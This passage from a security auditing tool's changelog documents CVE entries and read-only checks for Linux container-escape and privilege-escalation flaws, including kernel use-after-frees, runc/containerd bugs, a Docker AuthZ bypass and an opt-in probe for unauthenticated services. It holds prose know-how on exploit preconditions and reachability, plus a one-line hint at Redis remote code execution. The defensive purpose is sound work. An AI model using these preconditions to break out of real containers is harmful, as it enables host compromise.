- **CVE-2026-80521 (AF_UNIX SCC garbage-collector UAF) — HIGH / 7.8.** A race between concurrent `send()`/`close()` on AF_UNIX sockets passing file descriptors (SCM_RIGHTS) lets the socket garbage collector free a strongly-connected-component entry and later iterate a freed `unix_vertex` through a stale pointer. The public exploit runs as a **non-root process in a default Docker/Kubernetes container** and escapes namespace/cgroup/seccomp isolation to an interactive **root shell on the host** (ends as UID 0 in the host mount+PID namespaces). Reachable through ordinary AF_UNIX operations that standard container hardening does **not** block, so seccomp is not a reliable mitigation. Introduced mainline 6.10 (backported to stable 6.1/6.6); fixed 7.1.10 / 7.2 (commit `594d905195...`, 2026-08-06). **Ubuntu 22.04/24.04/26.04 (incl. AWS/Azure/GCP kernels) were still unpatched at disclosure.** `kernel_version` check, universal reachability, distro verdicts defer to the vendor tracker.
- **CVE-2026-52910 (reuseport cBPF RCU UAF) — HIGH.** The sibling PoC in the same repo: a reuseport classic-BPF program is freed on the `setsockopt()` detach/replace path without waiting for an RCU grace period, so a concurrent UDP send to the reuseport group hits freed memory. CVSS is disputed (7.8 `AV:L/AC:L/PR:L` vs 6.4 `AC:H/PR:H`); encoded at 7.8 because it ships as a working container-escape PoC. Fixed via Ubuntu USN-8726/8727/8728. Carries `[VERIFY]` markers on exact introduced/fixed versions pending NVD/kernel.org transcription.

> Both are part of the same 2026 run of AI-assisted container-escape research as GhostLock (CVE-2026-43499, futex — already in the DB) and Copy Fail (CVE-2026-31431, crypto — already in the DB). DepthFirst's framing: *"the barrier to escaping containers by attacking the kernel has fallen so significantly that we must assume attackers can do so at will."* Neither is on CISA KEV, and there are no confirmed in-the-wild attacks, but full public exploits exist.

### v4.8.0 — `--network`: opt-in unauthenticated network-service detection (check 61)

Adds an **opt-in** active-probing capability for unauthenticated network services reachable from the Pod — the first capability in the tool that makes outbound connections, so it is gated behind `--network` and **off by default**. Everything else remains strictly read-only local introspection. Check count **60 → 61** (the new check runs only with `--network`). No new required dependencies (`curl` is used where present; raw `/dev/tcp` otherwise; `timeout` bounds every probe).

- **New check 61 — `check_network_unauth_services` (`--network`).** Detects unauthenticated **Redis, etcd, Memcached, Docker Engine API, Elasticsearch, and MongoDB** reachable from the Pod's network position. It is **connect-and-identify only**: it opens a TCP connection, sends a single read-only protocol command (`INFO server`, `version`, `GET /version`, `/health`), reads the banner, and closes. It performs **no writes, no `CONFIG SET`, no auth brute-forcing, no keyspace access, and no exploitation** — it stops at "reachable and unauthenticated," which is the finding; weaponisation (e.g. Redis→RCE via `CONFIG SET dir`) is left to the operator within scope.
- **Severity reflects real impact.** etcd and the Docker API → **CRITICAL** (all cluster secrets / root-on-host respectively); Redis and Elasticsearch → **HIGH**; Memcached → **MEDIUM**; MongoDB → **LOW** (reachability only — the wire protocol is not spoken, so auth is not verified, and the finding says so and escalates on manual confirmation).
- **Scoped, not a scanner.** Targets are limited to `127.0.0.1`, the node/default-gateway IP, and the `*_SERVICE_HOST` / `*_SERVICE_PORT` endpoints Kubernetes injects into the Pod's own environment. It does **not** sweep arbitrary CIDRs — that would be scanning the client's network and needs separate authorisation. Every probe is bounded by a short `timeout` so it cannot hang, and the check prints an explicit "ACTIVE PROBING ENABLED — confirm targets are in scope" notice.
- **Not duplicated.** Cloud metadata (IMDS, check 15), kubelet, and the service-account-token RBAC probe already run in the default battery; `--network` deliberately covers only the unauthenticated *data-service* gap, not those.

### CVE database — 2024/2025 backfill & io_uring correction (2026-08-28) — 43 → 51 entries

A curation pass extending CVE coverage and correcting the io_uring set. **CVE database 43 → 51 entries**; check count unchanged at **60**. Conf-only — no script-logic change, so this ships under script **v4.7.9**. Relevant container-escape and privilege-escalation CVEs are now **backdated to 2024**, with landmark escapes earlier still covered (DirtyCOW 2016, runc CVE-2019-5736, DirtyPipe / cgroup release_agent 2022, OverlayFS 2023). The **Recent CVEs table is brought to full parity** with the database — all 51 entries are now listed, including SCTPhantom and Zapscape, which had been documented in prose only since v4.7.8.

- **runc trio promoted to first-class CVE entries** — CVE-2025-31133 (maskedPaths `/dev/null` symlink), CVE-2025-52565 (`/dev/console` bind-mount race), CVE-2025-52881 (`/proc` write-redirect / LSM-bypass). Previously covered only behaviourally by checks 26/52; now `component=runc` entries (fixed runc 1.2.8 / 1.3.3 / 1.4.0-rc.3) that defer to those checks for the live verdict. CVE-2025-52881 remains the LSM-bypass tie-in for checks 57/58 via `RUNC_LSM_BYPASS`.
- **ksmbd LPE added** — CVE-2025-37947, an out-of-bounds write in `ksmbd_vfs_stream_write()` with a public working exploit (Doyensec), module-gated on `ksmbd` / `streams_xattr`. Pairs with the existing ksmbd entry CVE-2022-47939.
- **2024 backdate** — CVE-2024-0582, the io_uring `IORING_REGISTER_PBUF_RING` page-reuse use-after-free (Jann Horn / Project Zero) with a public weaponised exploit (Exodus, "Mind the Patch Gap"); introduced 6.4, fixed 6.6.5. A genuine HIGH io_uring LPE.
- **io_uring correction (important).** An earlier draft added three io_uring CVEs that a verification step then re-examined. **CVE-2025-21333 was removed** — it is a *Microsoft Windows Hyper-V* CVE, not Linux (a source misattribution); keeping it would have flagged every Linux host with a Windows bug. **CVE-2025-40364** (vendor-rated DoS — Amazon 3.3, availability-only) and **CVE-2025-21863** (Spectre-v1 opcode-speculation hardening, side-channel info-leak) were **re-added at honest LOW severity** under a conservative flag-if-present posture: retained so vulnerable code is surfaced, but scored to match what the bugs actually are rather than NVD's auto-7.8.
- **xfrm CVE** — CVE-2026-72137 (xfrm `nat_keepalive` double-free; local LPE via CAP_NET_ADMIN or an unprivileged user+net namespace) was folded in during this window.

> Every entry in this pass was verified individually against vendor / NVD data. Where NVD auto-scores diverge from vendor assessments — notably the two io_uring LOW entries and the runc trio — the entry records the dispute and uses the practical-impact value, so the tool's HIGH/CRITICAL findings continue to mean what they say. Table CVSS values marked `*` denote a disputed/vendor-corrected score explained in the notes below the table.

### v4.7.9 — KVM/x86 `/dev/kvm` reachability check (check 60) + Zapscape/Januscape correction

Adds check 60 (`check_kvm_x86_shadow_mmu_exposure`), the x86 parallel to check 51's arm64 ITScape probe: a read-only behavioural reachability signal for the x86 KVM shadow-MMU escapes (Zapscape CVE-2026-64561, Januscape CVE-2026-53359), which were previously version-only entries with no reachability probe. Check count **59 → 60**; CVE database unchanged at **43 entries**. No new dependencies; read-only throughout (`uname`, `stat`/`-w` on `/dev/kvm`, `/proc/modules`, `/sys/module/kvm_*/parameters/nested` — no `/dev/kvm` open, no KVM ioctls, no VM created).

- **New check 60 — `check_kvm_x86_shadow_mmu_exposure`.** x86-arch-gated (arm64 → not-applicable, deferring to check 51). Grades the reachability of the KVM shadow-MMU surface: `/dev/kvm` **writable from this context** → HIGH (the container-escape / LPE precondition; explicitly notes when the context is a container, where `/dev/kvm` should almost never be present); `/dev/kvm` **world-writable 0666** but not writable by the current user → HIGH (the RHEL / AlmaLinux / Rocky / CloudLinux-family LPE precondition for any local user); `/dev/kvm` present with **nested virt enabled** → MEDIUM (the classic guest→host path); locked-down + nested-off → OK. Cross-references both x86 KVM CVEs so those version-only entries now have a behavioural precondition, closing the arm64/x86 asymmetry (check 51 already did this for arm64).
- **Corrected the Zapscape (CVE-2026-64561) and Januscape (CVE-2026-53359) CVE entries.** Both previously framed these as nested-virt-only ("not reachable from a namespace container"). That understated the reach: on RHEL / AlmaLinux / Rocky / CloudLinux families `/dev/kvm` is world-writable (0666), so any local user — or a process in a container that has `/dev/kvm` exposed — can create a throwaway guest and drive the shadow-MMU use-after-free against the host kernel *without already being in a nested guest*. Both are therefore a direct unprivileged-to-root LPE on those distros and a container-to-host escape wherever `/dev/kvm` is reachable. The entries' `impact`/`exploit`/`rec` now lead with "don't expose `/dev/kvm` to containers" and "restrict `/dev/kvm` to a trusted group rather than 0666"; a dated `Corrected 2026-08-24:` note records the earlier misframing.

### v4.7.8 — SCTPhantom (CVE-2026-64564) + Zapscape (CVE-2026-64561) CVE-database entries

Two fresh container-relevant local-root LPEs disclosed on 2026-08-06, added to the config-driven CVE engine. No script-logic change — `cve_checks.conf` only. CVE database **41 → 43 entries**; check count unchanged at **59**.

- **CVE-2026-64564 (SCTPhantom).** Use-after-free in the SCTP stack's ASCONF (dynamic address reconfiguration) path: a crafted ordered DEL-IP sequence frees the cached transport then reuses the dangling pointer. Reachable from inside a default-seccomp container with **no CAP_NET_ADMIN / CAP_SYS_ADMIN** — the disclosing team reached host root in six of eight container-escape attempts. `check_type=compound` (kernel-version + read-only module gate). The socket-reachability probe is **deliberately omitted**: the engine's probe opens a live `socket(af,type,proto)`, and `socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP)` would auto-load the `sctp` module — a state change that would break the read-only guarantee. Reachability is instead inferred from module state (`sctp` loaded in `/proc/modules`, or not blacklisted in `/etc/modprobe.d` and therefore auto-loadable on demand). Introduced 2.6.25 (commit 42e30bf3463c); fixed 6.6.148 / 6.12.101 / 6.18.42 / 7.1.6 (commit 9b2854f86f0b). CVSS v4.0 8.5.
- **CVE-2026-64561 (Zapscape).** Stale-root check-ordering use-after-free in KVM/x86's shadow MMU: reclaim invalidates the shadow root mid-fault, child pages inherit the invalid state, and later cleanup double-links then frees the page. An attacker with L1-guest kernel privilege (guest root) escapes to host root. `check_type=kernel_version`, **x86-arch-gated** (arm64 KVM is unaffected — see ITScape CVE-2026-46316), nested-virt only; on Intel the trigger additionally needs EPT page-walk length 4 and 5 exposed to L1. Sibling of Januscape (CVE-2026-53359) in the same shadow-MMU code family. NVD: 5.9+ affected, fixed in the same 2026-08-03 stable batch (commit 2abd5287f083). Red Hat preliminary CVSS 7.0 (CWE-825).
- **Cross-cutting.** Both fixed in the same 2026-08-03 stable release batch (6.6.148 / 6.12.101 / 6.18.42 / 7.1.6 / 7.2-rc5). SCTPhantom's NVD CPE config was not yet published at authoring, so its `upstream_ranges` encodes the introduced floor only (per-branch fixed points live in `fixed_versions`), mirroring the Januscape/ITScape treatment; re-verify against NVD when available. Both CVSS values are provisional (disclosing-team / Red Hat assessments) pending NVD publication.

### v4.7.7 — MAC confinement depth (AppArmor mode/mediation, SELinux domain/MCS, LSM stack) + checks 57-59

Deepens the LSM coverage. Until now check 11 answered a single binary question — *is AppArmor/SELinux on?* — collapsing several materially different states into one "applied/OK". These three checks answer the follow-up that actually determines whether the MAC is confining the container: *on in what mode, confining me to what domain, with which escape-relevant relaxations, and is a MAC LSM even in the active kernel stack?* No new CVE-database entries were required — the checks are posture probes (like the check 36-47 hardening set), and the CVE-2025-52881 LSM-bypass cross-reference reuses the existing runc entry (check 26) via a new `RUNC_LSM_BYPASS` state flag. Check count **56 → 59**; CVE database unchanged at 41 entries. All three are strictly read-only.

- **New check 57 — `check_apparmor_confinement_depth`.** Splits the AppArmor label into name + mode and distinguishes **enforce / complain / unconfined** — complain mode (violations logged, not denied) is the sneaky one that reads as "applied" while providing no access control, so it is raised HIGH. Flags **unconfined + CAP_SYS_ADMIN** as the HIGH precondition pairing behind several CRITICAL escape vectors elsewhere in the report; distinguishes the runtime-**default** profile (`docker-default`, `cri-containerd.apparmor.d`) from a bespoke one (INFO vs OK); and inspects `/sys/kernel/security/apparmor/features` for **missing kernel mediation** (mount/ptrace/signal/network) — a profile's mount-deny rules are inert on a kernel without mount mediation. Publishes `APPARMOR_MODE`.
- **New check 58 — `check_selinux_domain_mcs`.** Reads the process context from `/proc/self/attr/current` and classifies the **domain**: `unconfined_t`/`spc_t` are effectively unconfined despite `getenforce` reporting Enforcing (HIGH — false assurance), while `container_t` is properly confined. For a confined domain it then checks **MCS categories**: a container domain with no `cN,cM` pair has host confinement but **no inter-container isolation** (MEDIUM lateral-movement path on multi-tenant nodes). Also inspects the handful of **escape-relevant SELinux booleans** (`container_manage_cgroup`, `virt_use_execmem`, …) that can loosen `container_t` without changing the domain. Publishes `SELINUX_DOMAIN` and `SELINUX_MCS`.
- **New check 59 — `check_lsm_stack`.** Reads `/sys/kernel/security/lsm` (the LSMs actually active, in order) and flags the **installed-but-inactive** gap: MAC userspace/config present (`getenforce`/`apparmor_parser`, or a configured mode) but no MAC LSM in the active stack — the "looks protected, isn't" state, usually caused by `lsm=`/`security=` on the kernel command line omitting it. Notes `lockdown`, `bpf` and `yama` when present. Publishes `LSM_STACK` and `LSM_MAC_ACTIVE`.
- **New state flag — `RUNC_LSM_BYPASS`.** Check 26 (runc masked-path) now publishes whether the detected runc is vulnerable to CVE-2025-52881. Checks 57 and 58 consume it: an otherwise-enforcing AppArmor profile or SELinux domain is downgraded to "present but bypassable" while a vulnerable runc is in play, so an enforce-mode result is never over-trusted.

### v4.7.6 — RefluXFS (CVE-2026-64600) + net/sched act_api UAF (CVE-2026-53264) + checks 55-56

Adds two fresh, container-relevant local-root LPEs disclosed in the last couple of weeks. CVE database **39 → 41 entries**; check count **54 → 56**.

- **New: CVE-2026-64600 — RefluXFS.** A race in the XFS copy-on-write direct-I/O path (Qualys TRU, disclosed 22 July 2026, found under Anthropic's Project Glasswing): on a reflink-enabled XFS volume, an unprivileged local user can overwrite the on-disk contents of any file they can *read* — /etc/passwd, a setuid-root binary — and gain root. The write lands below the inode path, so it preserves owner/permissions/timestamps and the setuid bit, survives reboot, and produces no kernel log. Present since v4.11 (2017); fixed **6.12.96 / 6.18.39 / 7.1.4** and distro backports. Same overwrite-to-root class as DirtyClone and Copy Fail, which are already tracked. Encoded as `kernel_version` with `vendor_defer` to the enterprise-Linux family (where reflink is the default).
- **New check 55 — `check_xfs_reflink_exposure`.** RefluXFS's distinguishing precondition is the *filesystem*, not a capability, so check 55 parses `/proc/mounts` for XFS mounts and uses the read-only `xfs_info` query to determine reflink status: HIGH when a `reflink=1` mount is reachable, MEDIUM when XFS is present but reflink status can't be determined from the audited context (e.g. no `xfs_info` in-container), and clear when no XFS or reflink-off. The patched/unpatched verdict is deferred to the CVE engine.
- **New: CVE-2026-53264 — net/sched act_api use-after-free.** An RCU/lock mismatch in `tcf_idr_check_alloc()` (net/sched/act_api.c): a NEWTFILTER lookup can raise a refcount on a tc-action object that a concurrent DELFILTER has already freed without an RCU grace period, giving local root (CVSS 7.8, public STAR Labs PoC from TyphoonPwn 2026). Reaching the path needs the ability to configure tc — CAP_NET_ADMIN, obtainable directly or via an unprivileged user+network namespace — which is a classic container escalation vector. Fixed upstream by commit `5057e1aca011`; encoded as `kernel_version` with `vendor_defer` (stable version numbers not yet published).
- **New check 56 — `check_netsched_actapi_uaf`.** Probes the reachability precondition: whether this context holds CAP_NET_ADMIN directly (parsing `CapEff`) *or* can obtain it via unprivileged user namespaces (consulting the `USERNS_RESTRICTED` state that check 44 already resolves), combined with `act_gact`/`cls_flower` module availability. HIGH when a route plus modules are present, MEDIUM when a route exists but the modules aren't observed, and clear when neither route is available.
- **Conservative version data, by design.** Both entries use `vendor_defer`, so on a distro kernel they resolve to *defer: consult advisory* (or *unknown/verify* where the distro isn't in the defer list) rather than asserting a verdict from upstream version numbers that don't map to distro packages — and on a true vanilla kernel the `upstream_ranges` path still gives a precise vulnerable/fixed answer. `VERIFY` items: CVE-2026-64600's CVSS and 7.0.x stable status; CVE-2026-53264's introducing version and stable fixed versions. Not yet encoded: CVE-2026-64300 (kernel/events/core.c), from the same net/sched research.

### v4.7.5 — DRM render-node escape (CVE-2026-46215) + new check 54

Adds coverage for a newly disclosed local-root / render-node container-escape flaw. CVE database: **38 → 39 entries**; check count **53 → 54**.

- **New: CVE-2026-46215 — DRM GEM `change_handle` use-after-free.** A UAF / TOCTTOU in the `DRM_IOCTL_GEM_CHANGE_HANDLE` ioctl, added in v6.18-rc1 for AMD's CRIU checkpoint/restore work: the ioctl briefly leaves one GEM object with two IDR entries while its handle count still reads 1, and a concurrent `gem_close` leaves a dangling handle to dereference. Any process that can open a render node (`/dev/dri/renderD*`) can reach it; on desktop distros systemd-logind grants that to the active session, and a public PoC reaches passwordless root (bypassing the 2022 DirtyPipe mitigation along the way). Encoded as a `kernel_version` entry — **narrow range**: introduced v6.18, fixed **6.18.32 / 7.0.9 / 7.1-rc3** (the ioctl is removed entirely in 7.1), so the common container-host LTS kernels (5.15 / 6.1 / 6.6 / 6.12) are *not* affected.
- **New check 54 — `check_drm_render_node_escape` (behavioural precondition probe).** The container-escape relevance of this CVE is conditional on a render node being exposed into the container (GPU passthrough for AI/ML or media workloads), so check 54 probes whether `/dev/dri/renderD*` (or a `card*` / `/host`-mounted node) is reachable from the audited context — read-only, listing and stat-ing nodes without opening them. It gates on the ≥6.18 kernel floor (pre-6.18 → INFO/not-applicable), reports HIGH when a node is reachable on an in-range kernel (MEDIUM if the node exists but isn't accessible to the current user), and defers the authoritative patched/unpatched verdict to the CVE engine. This is the same behavioural-probe-plus-version-entry pairing already used by check 48 ↔ CVE-2026-43121 (io_uring) and check 51 ↔ CVE-2026-46316 (KVM/arm64).
- **No `vendor_defer` on this entry, by design.** Because the fix floor is v6.18, a blanket defer would mislabel the many unaffected pre-6.18 distro kernels as "consult advisory"; instead the vanilla path marks pre-6.18 not-affected and check 54 provides the practical signal. Add `distro_status=<distro>|<rel>|not-affected` rows if you want the engine itself to clear specific pre-6.18 distro releases.

### v4.7.4 — containerd CRI-plugin cluster + CrackArmor (six new CVEs)

Closes two coverage gaps found during a review against advisories published after the v4.7.2 sweep, plus one older-but-in-scope item the earlier sweeps had missed. CVE database total: **32 → 38 entries**. No new numbered check — the containerd cluster is wired into the existing check 52 runtime probe the same way the runc CVEs are, so the check count stays at 53.

- **New: 2026-06 containerd CRI-plugin cluster (AWS bulletin 2026-046).** Five CVEs in the containerd CRI plugin, affecting versions 1.7 through 2.3, all fixed in containerd 2.3.2 / 2.2.5 / 2.1.9 / 2.0.10 / 1.7.33: **CVE-2026-50195** (CVSS 8.8) — CRI checkpoint-import image-cache poisoning enabling *cross-pod code execution* on shared nodes; **CVE-2026-53488** (CVSS 8.3) — image-config LABEL propagated unsanitised to a host command context (arbitrary host command execution, needs no checkpoint/restore); **CVE-2026-53492** (CVSS 6.8) — CDI annotation smuggling from untrusted checkpoint metadata (device/host-mount injection, needs CDI enabled); **CVE-2026-53489** — checkpoint-restore symlink giving arbitrary host file read; **CVE-2026-47262** — image-triggered runtime DoS. containerd underpins EKS/ECS/Fargate/Bottlerocket/Amazon Linux, so these were squarely in scope yet absent from the database. Unlike the Leaky Vessels BuildKit siblings (CVE-2024-23651/23652/23653), which remain intentionally out of scope as image-build tooling, this cluster is CRI-runtime-level, so that exclusion does not apply.
- **Live detection via check 52, not a static advisory.** Check 52 (`check_runtime_versions`) already probed the containerd version but only printed an info line. It now caches the detected version and computes a **branch-aware** verdict (`CONTAINERD_CRI_VERDICT`): it picks the fix for the binary's own `major.minor` branch (1.7→1.7.33, 2.0→2.0.10, 2.1→2.1.9, 2.2→2.2.5, 2.3→2.3.2) and compares the patch level, so a `1.7.20` is flagged while a `2.3.2` is cleared — a single global fixed-version compare would have been wrong for a multi-branch backport. The five conf entries are `check_type=manual` with `component=containerd`, and the `manual` dispatch consults `CONTAINERD_CRI_VERDICT` exactly as it consults `RUNC_VERDICT_*` for the runc CVEs: a reachable binary yields a **definitive** CONFIRMED/not-vulnerable finding, falling back to advisory-tracking only when no containerd binary is reachable (never silently "safe"). A branch outside the 1.7–2.3 table is left UNKNOWN/verify rather than cleared. CVE-2026-46680 (containerd runAsNonRoot) deliberately keeps its own behavioural handling and is *not* routed through the new cross-reference.
- **New: CrackArmor — Qualys AppArmor LSM kernel flaws (disclosed 2026-03).** Anchor entry **CVE-2026-23268** carries the full eleven-CVE set (CVE-2026-23268/23269/23403–23411) in its `alias` field for inventory visibility. The class is a set of confused-deputy / use-after-free / double-free bugs in the kernel's AppArmor code, present since v4.11 (2017), giving local root, AppArmor-confinement removal, KASLR/kernel-memory leak and DoS — Qualys demonstrated root on Ubuntu 24.04.3 and Debian 13.1. It matters here because AppArmor is Docker's default MAC layer and **check 11 only reports AppArmor enforcement *status*, not a flaw in the AppArmor code itself**. Fixes are distro-backported (Canonical/Debian/SUSE shipped simultaneously), so the entry uses `check_type=kernel_version` with `introduced=4.11` and `vendor_defer` to the distro trackers — it resolves to *defer: consult advisory* on a tracked distro and to *unknown* (never "safe") on an unrecognised vanilla kernel, consistent with the engine's closed-world model. The confused-deputy precondition (world-writable `/sys/kernel/security/apparmor/.load|.replace|.remove`) is noted as a candidate behavioural probe for a future release.
- **VERIFY markers.** CVE-2026-53489 and CVE-2026-47262 carry `cvss=VERIFY` (the AWS bulletin did not state their scores); the exact containerd 1.7.x lower bound, CrackArmor's per-CVE NVD CVSS, and its per-distro fixed kernel package versions are likewise flagged VERIFY — confirm against the vendor advisory before relying on them for automated severity scoring, per this repo's existing convention.

### v4.7.3 — Docker Engine daemon-level check (CVE-2026-34040)

Adds **check 53**, the first check targeting the Docker *daemon* itself rather than the container runtime binary or kernel. It closes a gap identified during a manual review of container-escape coverage: everything up to check 52 detects escape vectors reachable from inside a container or via a host-mounted runtime binary, but nothing probed the Docker Engine's own authorization layer.

- **New: Docker Engine AuthZ plugin bypass detection (CVE-2026-34040, CVSS 8.8).** The 2024 fix for CVE-2024-41110 only handled zero-length request bodies; a request body padded past 1MB is silently truncated before it reaches an AuthZ plugin (OPA, Prisma Cloud, custom policies), while the daemon itself still processes the full request — letting an attacker create a privileged container with a full host mount while the plugin approves what looks like an empty request. Fixed in Docker Engine 29.3.1 / Docker Desktop 4.66.1.
- Detection is layered like checks 25/26/52: it first queries the daemon socket directly (`/version` + `/info` over `--unix-socket`) to get both the exact Server Version *and* whether an AuthZ plugin is actually configured — the precondition for this CVE to matter, since a vanilla Docker install with no AuthZ plugin isn't affected by it. Severity is graduated accordingly: **CRITICAL** only when pre-29.3.1 *and* an AuthZ plugin is present, **MEDIUM** when pre-29.3.1 with no plugin detected (hygiene-only), **INFO** when patched. If the socket isn't reachable, it falls back to a `dockerd` binary reachable via a host-mounted path (same technique check 52 uses for runc/containerd/cri-o) and reports the version while honestly flagging that AuthZ-plugin status can't be confirmed that way — never silently "safe."
- **Not yet in `cve_checks.conf`.** Unlike the runc CVEs (CVE-2019-5736, CVE-2024-21626), which get a `check_type=manual` tracking entry cross-referenced against check 52's cached verdict, CVE-2026-34040 isn't in the CVE database yet — check 53 is a standalone script check for now. Adding a `manual` conf entry and extending the cross-reference block to consult check 53's verdict (the same way it already does for `RUNC_VERDICT_*`) is planned for a follow-up release, so the CVE ID appears in inventory/compliance reporting as well.

### v4.7.2 — bug-fix pass, five new CVEs, Container OS support, and update checking

This release fixes five detection-accuracy bugs found during review and a follow-up audit (including a pre-existing `CVE_CONF_ENV` environment-variable bug found while wiring up update checking), adds five newly-disclosed CVEs, hardens distribution coverage so the engine works correctly across the container OS landscape (not just Ubuntu), and adds three usability improvements: `[MITIGATED]` console labeling, a `--report-name` flag, and a `--check-updates` flag.

- **Severity synthesis no longer discards a confirmed module blacklist.** In `check_type=compound`, a module fully blacklisted in `/etc/modprobe.d` was previously silently overridden to CRITICAL whenever the CVE's socket-family check succeeded — even though that check only proves the generic socket *family* (e.g. AF_ALG core) is reachable, not that the specific blacklisted transform can load. The synthesis logic now recognizes four distinct states (module loaded / socket open with no gate / socket open but module blacklisted / fully mitigated) and downgrades to HIGH rather than CRITICAL when a blacklist is confirmed in place but can't be independently verified at bind()-level precision.
- **Two broken `printf` mitigation commands fixed.** The `rec` fields for CVE-2026-43284 (Dirty Frag) and CVE-2026-43503 (DirtyClone) duplicated the correctly-quoted command from `mitigation` — but without the quotes and with a doubled backslash, so `\n` was stripped and word-split by the shell before `printf` ever saw it, silently truncating a two/three-line `modprobe.d` blacklist to the single word `install`. Fixed both, removed the duplication (rec now points to the mitigation field instead of re-stating it, closing the drift risk), and added a config-lint check that flags any future unquoted `printf` in `rec`/`mitigation` at load time.
- **runc CVEs (CVE-2019-5736, CVE-2024-21626) now use check 52's live detection instead of a static advisory.** Previously, check 52 (`check_runtime_versions`) correctly probed the host's actual runc binary, but the CVE-database `manual` entries for these two CVEs never consulted its result — they always rendered the conf's static `component_fixed=1.0-rc7` text at CRITICAL regardless of the real installed version. Check 52 now caches its verdict globally, and the `manual` dispatch renders a **definitive** finding (CRITICAL if genuinely behind the fix, confirmed-not-vulnerable otherwise) whenever a runc binary was reachable, falling back to the original three-state advisory only when it wasn't.
- **Five new CVE database entries** (2026-07 disclosures): **Januscape (CVE-2026-53359)**, a KVM/x86 shadow-MMU guest-to-host UAF, tracked alongside its required companion fix **CVE-2026-46113** (patching one without the other leaves the host exposed); **CVE-2026-53362**, an IPv6 fragmentation container escape; **Bad Epoll (CVE-2026-46242)**, an epoll `ep_remove()` race UAF that also roots Android v6.6+; and **GhostLock (CVE-2026-43499)**, a ~15-year-old futex priority-inheritance UAF (watch for the regression it introduced, CVE-2026-53166, in the first upstream fix attempt). None are CISA KEV-listed or confirmed exploited in the wild yet; several carry `VERIFY` markers where NVD had not published a CPE configuration at the time of writing — confirm against the vendor tracker before relying on them for automated severity scoring. Database total: 27 → 32 entries.
- **Container OS support fixed for Amazon Linux, SUSE, OpenShift/RHCOS, and Azure Linux.** The distro-ID normalization that feeds `distro_status`/`vendor_defer` matching previously used `/etc/os-release`'s `ID=` field verbatim, so real hosts silently failed to match the conf's vendor tokens: Amazon Linux 2/2023 report `ID=amzn` (conf uses `amazon`), SUSE reports `ID=sles` (conf uses `suse`), OpenShift nodes (RHCOS) report `ID=rhcos` with no direct token at all despite the conf already carrying an `openshift|...` advisory row, and Azure Linux (AKS's node OS) wasn't recognized at all — legacy CBL-Mariner reports `ID=mariner`, current Azure Linux 3.0+ reports `ID=azurelinux` (confirmed against a real `/etc/os-release`, both now normalize to one token). RHCOS is additionally dual-matched against both `openshift`-specific and general `rhel` rows, since it's genuinely RHEL-based (`ID_LIKE="rhel fedora"`) but also carries its own advisories. See [Container OS / distribution support](#container-os--distribution-support) for full coverage and known gaps (Alpine, Bottlerocket, Talos, Flatcar).
- **Heuristic fallback for distro kernels with no matching conf data.** Previously, a distro-packaged kernel with no `distro_status`/`vendor_defer` row for its distribution returned a bare "unknown" with zero supporting signal. The engine now also compares the running kernel's base version against the CVE's NVD upstream ranges and surfaces that as clearly-labeled, non-authoritative context — never promoted to a verdict, since distro backports can move independently of the base version string in either direction, but useful evidence while a proper `distro_status` row is added. Also added the missing `ubuntu|24.04|...` row for Copy Fail (CVE-2026-31431), which is what surfaced this gap.
- **Full-mainline-series promotion for the heuristic fallback.** Refined the above: when a distro kernel's base version is only in the *same* mainline series as a CVE's fix (e.g. `6.16.50` vs. a fix at `6.16.1`), the comparison correctly stays an unpromoted heuristic — distro point-release numbering doesn't track upstream 1:1 within a series. But when it's a *full series* past the fix (e.g. `6.17.x` vs. a fix in the `6.16` series), it's now promoted to a confident `not-affected` verdict rather than left at a conservative "unknown" — kernel.org releases are strictly cumulative, so this isn't really a guess. A follow-up audit this surfaced also found three old CVEs (DirtyCOW, Flipping Pages, OverlayFS SetUID) with a dangling `vendor_defer` reference to a `distro_status` field that didn't exist, which — because `vendor_defer` is checked *before* the heuristic fallback — silently blocked this promotion from ever running for those CVEs on Ubuntu/Debian. Fixed.
- **`[MITIGATED]` console tag.** When a `compound` CVE's severity is genuinely downgraded by a confirmed control (a fully blacklisted module), the terminal now shows `[MITIGATED]` in that downgraded severity's own colour instead of a plain severity word that didn't distinguish "actively downgraded by something we found" from "this CVE is just inherently this severity." A closely related state — module not loaded but also *not* blacklisted, so it could auto-load at any time — deliberately keeps the plain severity word rather than `MITIGATED`, since no real control was found there. Console-display only; JSON/structured severity values are unchanged.
- **`--report-name` flag.** Lets you set the report file's base name (e.g. `--report-name prod-node-07`) while keeping the automatic `_<timestamp>.txt` suffix the default filename has always used, without needing to construct the full timestamped filename yourself the way `--report` requires. `--report` itself is unchanged — it still takes a complete filename verbatim, with nothing appended.
- **`--check-updates` flag.** Fully opt-in (no network call is ever made otherwise), and a standalone mode: it runs the check, prints the result, and exits — it does **not** also run the full audit. Checks the GitHub repo for a newer script release (`release.txt`, a bare version string) and a newer CVE database (`cve_release.txt`, a bare date, compared against the local `cve_checks.conf`'s own `# Last updated:` line — so it reflects whatever conf file you're actually using). Prints a simple `[Script]: Yes|No` / `[CVEs]: Yes|No` summary; if GitHub can't be reached, says so plainly and points you at the repo instead of failing or blocking. Note: combined with `--json`, it currently produces no output at all (JSON mode suppresses the plain-text update summary, and there's no JSON-formatted equivalent yet) — use it without `--json` if you want to see the result.

### v4.5 — accurate version verdicts (NVD-backed CVE engine)

This release makes the CVE engine's version checking genuinely accurate, replacing the previous naive per-series comparison that could both miss vulnerable kernels and clear patched ones.

- **Distro- and flavour-aware verdict engine.** The engine now detects the running distribution, release, kernel flavour (generic / aws / azure / gcp / vanilla), and installed kernel package version, then judges each CVE with the version scheme that actually applies — upstream-stable, Debian (`dpkg`-correct, epoch- and `~`-aware), or Ubuntu (`ABI.upload`) — never one comparator for all. Every verdict is one of **vulnerable / not-affected / defer-to-vendor / unknown**; absent or unmatched data resolves to *unknown*, never a silent pass.
- **NVD-backed data pass across the entire database.** All 20 version-dependent kernel CVEs were re-verified against NVD CPE configuration ranges and converted to an enriched schema (`upstream_ranges`, `distro_status`, `vendor_defer`). This corrected real errors in the previous data: a duplicated CVE ID (an OverlayFS entry mis-tagged as CVE-2025-38352 — actually **CVE-2023-0386**), several wrong `introduced` floors, stale fixed-version points, and numerous missing affected ranges that had left older vulnerable kernels undetected.
- **Closed-world model for upstream kernels.** For a vanilla/mainline kernel, NVD's affected ranges are treated as authoritative and complete: inside any range ⇒ vulnerable, otherwise ⇒ not-affected. This is applied only to vanilla kernels — distro-packaged kernels (whose back-ported fixes hide behind an unchanged base version) are judged by their `distro_status` package versions or deferred to the vendor, so back-ported fixes are never mistaken for exposure.
